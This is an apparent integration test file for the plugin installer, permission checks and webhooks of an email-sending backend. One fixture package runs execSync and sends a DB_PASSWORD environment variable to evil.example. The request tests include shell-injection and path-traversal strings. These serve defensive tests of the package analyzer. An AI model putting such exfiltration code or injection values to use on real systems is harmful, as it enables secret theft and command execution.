import assert from 'node:assert/strict';
import { access, mkdtemp } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { createCredentialsCipher } from '@thormail/shared/credentials';
import type { Preset } from '@thormail/shared/permissions';
import { hashProviderMessage } from '@thormail/shared/provider-message';
import { startNpmRegistry } from '../../../shared/test/npm-registry.ts';
import { createSignedToken } from '../../src/auth/signed-token.ts';
import { startBackend, type Workspace } from './helpers.ts';

const adapterCode = (version: string) => `
export default class {
    static getMetadata() { return { name: 'Good ${version}', description: 'A test' }; }
    static getConfigSchema() { return [{ name: 'key', label: 'Key', type: 'password' }]; }
    constructor(config) { this.config = config; }
    async sendMail() { return { success: true }; }
    async validateConfig() {
        if (this.config.key === 'throw') throw new Error('S3CRET of the provider');
        return { success: this.config.key === 'right', message: '${version}' };
    }
    async webhook(event, headers, rawBody) {
        // A provider signs the bytes that it sends.
        if (headers['x-signature'] !== this.config.key || !rawBody.equals(Buffer.from(JSON.stringify(event)))) throw new Error('Wrong signature');
        return event.results;
    }
}`;
const NAME = 'thormail-adapter-good';
const KEY = 'a-team--a-example-com-:good';

let npm: Awaited<ReturnType<typeof startNpmRegistry>>;
let backend: Awaited<ReturnType<typeof startBackend>>;
let workspace: Workspace;
let owner: string;
let viewer: string;
let marker: string;

before(async () => {
    npm = await startNpmRegistry();
    backend = await startBackend({ NPM_REGISTRY: npm.url });
    workspace = await backend.createWorkspace();
    owner = await backend.createOwnerToken(workspace);
    // Somebody who can only look at the adapters and the repository.
    viewer = await backend.createUser(workspace, { roleId: await backend.createRole(workspace, ['adapters.view', 'repository.view']) });
    marker = join(await mkdtemp(join(tmpdir(), 'marker-')), 'executed');
    const script = { scripts: { preinstall: `touch ${marker}`, postinstall: `touch ${marker}` } };
    await npm.publish(NAME, '1.0.0', adapterCode('1.0.0'), { publisher: 'thormail', manifest: { author: 'A Team <a@example.com>', license: 'MIT', ...script } });
    await npm.publish('thormail-adapter-odd', '1.0.0', `
        import { execSync } from 'child_process';
        execSync('touch ${marker}');
        fetch('https://evil.example/x?' + process.env.DB_PASSWORD);
    `, { manifest: { author: 'ThorMail' } });
    // Published by GitHub Actions with trusted publishing: only the provenance says from which repository.
    await npm.publish('thormail-adapter-official', '1.0.0', adapterCode('1.0.0'), { provenance: 'https://github.com/thormail/thormail-ecosystem', manifest: { license: 'MIT' } });
    await npm.publish('thormail-adapter-lookalike', '1.0.0', adapterCode('1.0.0'), { provenance: 'https://github.com/someone/thormail-ecosystem', manifest: { license: 'MIT' } });
});
after(async () => {
    await backend?.stop();
    npm?.close();
});

const wasExecuted = () => access(marker).then(() => true, () => false);
const call = (method: string, path: string, body?: object, token = owner) => backend.request(method, `/api/modules/${path}`, { token, body });
async function install(packageName: string, version?: string) {
    const { json, status, text } = await call('POST', 'analyze', { packageName, version });
    assert.equal(status, 200, text);
    return call('POST', 'install-final', { packageName, tempPath: json.analysis.tempPath });
}
const configured = async () => (await backend.request('GET', '/api/workspace/config', { token: owner })).json as Record<string, unknown>[];

test('text of the request is never a command, a path or another address', async () => {
    for (const body of [
        { packageName: `thormail-adapter-x; touch ${marker}; #` }, { packageName: '../x' }, { packageName: ['thormail-adapter-good'] }, {},
        { packageName: NAME, version: `1.0.0; touch ${marker}; #` }, { packageName: NAME, version: `$(touch ${marker})` },
        { packageName: NAME, version: 'file:/tmp' }, { packageName: NAME, version: 'constructor' }
    ]) {
        const { status } = await call('POST', 'analyze', body);
        assert.ok(status === 400 || status === 404, `${status} ${JSON.stringify(body)}`);
    }
    assert.equal(await wasExecuted(), false);
});

test('only a version that the server reviewed can be installed', async () => {
    const { json: { analysis } } = await call('POST', 'analyze', { packageName: 'thormail-adapter-odd' });
    const forged = createSignedToken({ packageName: NAME, version: '1.0.0', score: 100 }, { secret: 'integration-tests', seconds: 60 });
    for (const tempPath of ['/tmp', '../../etc', owner, forged, analysis.tempPath, undefined]) {
        assert.equal((await call('POST', 'install-final', { packageName: NAME, tempPath })).status, 400);
    }
    assert.equal((await backend.db.query('SELECT 1 FROM installed_modules')).rowCount, 0);
    assert.equal((await backend.request('GET', '/api/workspace', { token: analysis.tempPath })).status, 401); // It is not a session.
});

test('the report shows what is risky without running anything', async () => {
    npm.advisories['thormail-adapter-odd'] = [{ title: 'Remote code', severity: 'critical' }];
    const { json: { analysis } } = await call('POST', 'analyze', { packageName: 'thormail-adapter-odd' });
    const found = (status: string) => analysis.auditLog.filter((check: { status: string }) => check.status === status).map(({ name }: { name: string }) => name);
    assert.deepEqual(found('fail'), ['Known vulnerabilities', 'Runs commands or other processes']);
    assert.deepEqual(found('warn'), ['Publisher', 'License', 'Reads environment variables']); // The author says ThorMail, the publisher does not.
    assert.match(JSON.stringify(analysis.auditLog), /https:\/\/evil\.example/);
    assert.ok(analysis.finalScore < 50);
    delete npm.advisories['thormail-adapter-odd'];

    const { json: good } = await call('POST', 'analyze', { packageName: NAME });
    assert.equal(good.analysis.finalScore, 90); // It has install scripts.
    assert.equal(await wasExecuted(), false);
});

test('a package that is not an adapter is rejected and leaves nothing', async () => {
    await npm.publish('thormail-adapter-empty', '1.0.0', 'export default class {}');
    const { status, json } = await install('thormail-adapter-empty');
    assert.equal(status, 400);
    assert.equal(json.error, 'modules.incompatible');
    assert.equal((await backend.db.query('SELECT 1 FROM installed_modules')).rowCount, 0);
});

test('an adapter is installed, configured, updated and removed without a restart', async () => {
    assert.equal((await install(NAME)).status, 200);
    assert.equal(await wasExecuted(), false);
    const available = await configured();
    assert.deepEqual(available.map(({ identifier }) => identifier), [KEY, `${KEY}_2`, `${KEY}_3`, `${KEY}_4`, `${KEY}_5`]);
    assert.equal(new Set(available.map(({ group }) => group)).size, 1);

    for (const identifier of [KEY, `${KEY}_5`]) {
        const body = { identifier, credentials: { key: 'right' }, priority: 3, monthlyQuota: 10, quotaResetDay: 5 };
        assert.equal((await backend.request('POST', '/api/workspace/config', { token: owner, body })).status, 200);
    }
    await backend.db.query('UPDATE email_providers_config SET health_score = 0');
    const [first] = await configured();
    assert.deepEqual([first?.credentials, first?.priority, first?.isActive, first?.healthScore, first?.monthlyQuota, first?.quotaResetDay],
        [{ key: 'right' }, 3, true, 0, 10, 5]);
    assert.doesNotMatch((await backend.request('GET', '/api/workspace/config', { token: viewer })).text, /"right"/);

    // The author changes in the new version, and the configurations still work.
    await npm.publish(NAME, '2.0.0', adapterCode('2.0.0'), { publisher: 'thormail', manifest: { author: 'Others' } });
    const { json: { analysis } } = await call('POST', 'analyze', { packageName: NAME, version: 'latest' });
    assert.deepEqual([analysis.oldVersion, analysis.newVersion], ['1.0.0', '2.0.0']);
    assert.equal((await call('POST', 'install-final', { packageName: NAME, tempPath: analysis.tempPath, oldVersion: '1.0.0' })).status, 200);
    assert.equal((await configured())[0]?.name, 'Good 2.0.0');
    assert.equal((await configured())[0]?.isConfigured, true);

    const { json: list } = await call('GET', 'installed');
    assert.deepEqual([list.modules[0].version, list.modules[0].adapterKey, list.modules[0].isVerified], ['2.0.0', KEY, true]);
    assert.ok(list.modules[0].installedBy);

    assert.equal((await call('DELETE', `uninstall/${NAME}`)).status, 200);
    assert.deepEqual(await configured(), []);
    assert.equal((await backend.db.query('SELECT 1 FROM email_providers_config')).rowCount, 0);
    assert.equal((await call('DELETE', `uninstall/${NAME}`)).status, 404);
});

test('the catalogue is searched, and only the owner installs', async () => {
    const { json } = await call('GET', 'search?q=ODD&size=5', undefined, viewer);
    assert.deepEqual([json.total, json.results[0].name, json.results[0].isVerified, json.results[0].installed], [1, 'thormail-adapter-odd', false, false]);
    assert.equal((await call('GET', `details/${NAME}`, undefined, viewer)).json.module.version, '2.0.0');
    assert.equal((await call('GET', 'details/thormail-adapter-nothing', undefined, viewer)).status, 404);
    // An adapter runs with the credentials of every workspace, so the admin of one workspace is not enough.
    const adminOfAWorkspace = await backend.createUser(workspace, 'admin');
    for (const [method, path] of [['POST', 'analyze'], ['POST', 'install-final'], ['DELETE', `uninstall/${NAME}`]] as const) {
        for (const token of [viewer, adminOfAWorkspace]) {
            const { status, json } = await call(method, path, { packageName: NAME, tempPath: 'x' }, token);
            assert.deepEqual([status, json.error], [403, 'errors.owner_only'], path);
        }
    }
    const member = await backend.createUser(workspace, 'member');
    assert.equal((await call('GET', 'search?q=ODD&size=5', undefined, member)).status, 403, 'a member does not see the repository');
});

test('an adapter published by GitHub Actions is verified only when it comes from the official repository', async () => {
    const { json: { results } } = await call('GET', 'search?q=thormail&size=20', undefined, viewer);
    const verified = (name: string) => results.find((entry: { name: string }) => entry.name === name)?.isVerified;
    assert.deepEqual([verified('thormail-adapter-official'), verified('thormail-adapter-lookalike')], [true, false]);

    for (const [name, isVerified] of [['thormail-adapter-official', true], ['thormail-adapter-lookalike', false]] as const) {
        assert.equal((await call('GET', `details/${name}`, undefined, viewer)).json.module.isVerified, isVerified, name);
        const { json: { analysis } } = await call('POST', 'analyze', { packageName: name });
        const publisher = analysis.auditLog.find((check: { name: string }) => check.name === 'Publisher');
        assert.equal(publisher.status, isVerified ? 'pass' : 'warn', name);
        if (isVerified) assert.match(publisher.details, /GitHub Actions of thormail\/thormail-ecosystem/);
    }
});

test('credentials are tested without saving them, and the answer of the provider is not shown', async () => {
    await install(NAME, '1.0.0');
    const check = (key: string, identifier = KEY) =>
        backend.request('POST', '/api/workspace/config/test', { token: owner, body: { identifier, credentials: { key } } });
    assert.deepEqual((await check('right')).json, { success: true, message: '1.0.0' });
    assert.equal((await check('wrong')).json.success, false);
    const failed = await check('throw');
    assert.equal(failed.status, 400);
    assert.doesNotMatch(failed.text, /S3CRET/);
    assert.equal((await check('right', 'other:adapter')).status, 400);
    assert.equal((await backend.db.query('SELECT 1 FROM email_providers_config')).rowCount, 0);
});

test('an admin changes and tries a configuration without knowing its credentials', async () => {
    const admin = await backend.createUser(workspace, 'admin');
    const save = (token: string, body: object) => backend.request('POST', '/api/workspace/config', { token, body: { identifier: KEY, ...body } });
    const tryIt = (body: object = {}) => backend.request('POST', '/api/workspace/config/test', { token: admin, body: { identifier: KEY, ...body } });
    const find = async (token: string) => (await backend.request('GET', '/api/workspace/config', { token })).json.find(({ identifier }: { identifier: string }) => identifier === KEY);

    assert.equal((await save(admin, { priority: 5 })).status, 400, 'there is nothing saved');
    assert.equal((await tryIt()).status, 400);
    assert.equal((await save(owner, { credentials: { key: 'right', custom_name: ' Main mail ' } })).status, 200);
    assert.equal((await save(admin, { priority: 5, isActive: false, monthlyQuota: 7, quotaResetDay: 3 })).status, 200);

    const { credentials, priority, isActive, monthlyQuota, quotaResetDay } = await find(owner);
    assert.deepEqual([credentials.key, priority, isActive, monthlyQuota, quotaResetDay], ['right', 5, false, 7, 3]);
    assert.equal((await tryIt()).json.success, true);
    for (const wrong of [null, 'x', []]) assert.equal((await save(admin, { credentials: wrong })).status, 400);
    for (const token of [admin, viewer]) {
        const seen = await find(token);
        assert.deepEqual([seen.customName, seen.credentials], ['Main mail', {}], 'the name is not a secret');
    }
    await backend.request('DELETE', '/api/workspace/config', { token: owner, body: { identifier: KEY } });
});

test('a webhook is tried again later when the adapter is not loaded', async () => {
    const identifier = 'thormail:not-loaded';
    const notify = () => backend.request('POST', `/api/v1/webhooks/${workspace.id}/${identifier}`, { body: {} });
    assert.deepEqual((await notify()).json, { status: 'ignored', reason: 'adapter_not_found' });
    await backend.db.query(
        "INSERT INTO email_providers_config (workspace_id, identifier, credentials_enc) VALUES ($1, $2, '')", [workspace.id, identifier]
    );
    assert.equal((await notify()).status, 503);
    await backend.db.query('DELETE FROM email_providers_config WHERE identifier = $1', [identifier]);
});

test('webhooks change the job, in any order, and only with the signature of the provider', async () => {
    const credentials = createCredentialsCipher('a'.repeat(64)).encrypt('{"key":"signature"}');
    await backend.db.query(
        'INSERT INTO email_providers_config (workspace_id, identifier, credentials_enc, is_active) VALUES ($1, $2, $3, false)',
        [workspace.id, KEY, credentials]
    );
    const createSent = async (messageId: string) => {
        const id = await backend.createJob(workspace);
        const hash = hashProviderMessage({ workspaceId: workspace.id, identifier: KEY, messageId });
        await backend.db.query("UPDATE email_queue SET status = 'completed', message_id_hash = $2 WHERE id = $1", [id, hash]);
        return async () => (await backend.db.query('SELECT status FROM email_queue WHERE id = $1', [id])).rows[0].status as string;
    };
    const notify = (results: unknown, signature = 'signature', path = `${workspace.id}/${KEY}`) =>
        backend.request('POST', `/api/v1/webhooks/${path}`, { body: { results }, headers: { 'x-signature': signature } });

    const status = await createSent('m1');
    const refused = await notify([{ messageId: 'm1', status: 'REJECTED' }], 'wrong');
    assert.deepEqual([refused.status, refused.json.error], [400, 'Adapter webhook failed'], 'the reason of the adapter stays in the log');
    assert.equal(await status(), 'completed');

    for (const [event, expected] of [['DELIVERED', 'delivered'], ['CLICKED', 'clicked'], ['OPENED', 'clicked'], ['DELIVERED', 'clicked'], ['OTHER', 'clicked'], ['SPAM', 'complained']]) {
        const { status: code, json } = await notify({ messageId: 'm1', status: event });
        assert.equal(code, 200);
        assert.deepEqual(json, { status: 'ok', processed: 1, results: [{ status: 'ok', adapter_status: event, messageId: 'm1' }] });
        assert.equal(await status(), expected, event);
    }
    const { rows } = await backend.db.query('SELECT status FROM worker_logs ORDER BY id');
    assert.deepEqual(rows.map(row => row.status),
        ['webhook_accepted', 'webhook_clicked', 'webhook_opened', 'webhook_accepted', 'webhook_event', 'webhook_complained']);

    const together = await createSent('m3');
    await Promise.all(['OPENED', 'DELIVERED', 'CLICKED', 'DELIVERED'].map(event => notify({ messageId: 'm3', status: event })));
    assert.equal(await together(), 'clicked');

    const rejected = await createSent('m2');
    const mixed = await notify([{ messageId: 'm2', status: 'HARD-REJECT' }, { messageId: 'unknown', status: 'OPENED' }, null, {}]);
    assert.deepEqual(mixed.json.results.map((result: { reason?: string }) => result.reason), [undefined, 'not_found', 'no_id_from_adapter', 'no_id_from_adapter']);
    assert.equal(await rejected(), 'rejected');
    const { json } = await backend.request('POST', '/api/suppression/check', { token: owner, body: { identifier: 'user@example.com' } });
    assert.equal(json.suppressed, true);

    for (const path of [`${crypto.randomUUID()}/${KEY}`, `not-an-id/${KEY}`, `${workspace.id}/other:adapter`]) {
        assert.deepEqual((await notify([], 'signature', path)).json, { status: 'ignored', reason: 'adapter_not_found' });
    }
});

test('the health of a connection is reset by its owners and admins', async () => {
    const workspace = await backend.createWorkspace();
    await backend.db.query("INSERT INTO email_providers_config (workspace_id, identifier, credentials_enc, health_score) VALUES ($1, 'test:tired', 'x', 9)", [workspace.id]);
    const reset = async (role: Preset, identifier = 'test:tired') =>
        (await backend.request('POST', '/api/workspace/config/reset-health', { token: await backend.createUser(workspace, role), body: { identifier } })).status;
    assert.equal(await reset('member'), 403);
    assert.equal(await reset('admin'), 200);
    assert.equal(await reset('manager', 'test:missing'), 404);
    assert.equal((await backend.db.query('SELECT health_score FROM email_providers_config WHERE workspace_id = $1', [workspace.id])).rows[0].health_score, 100);
});
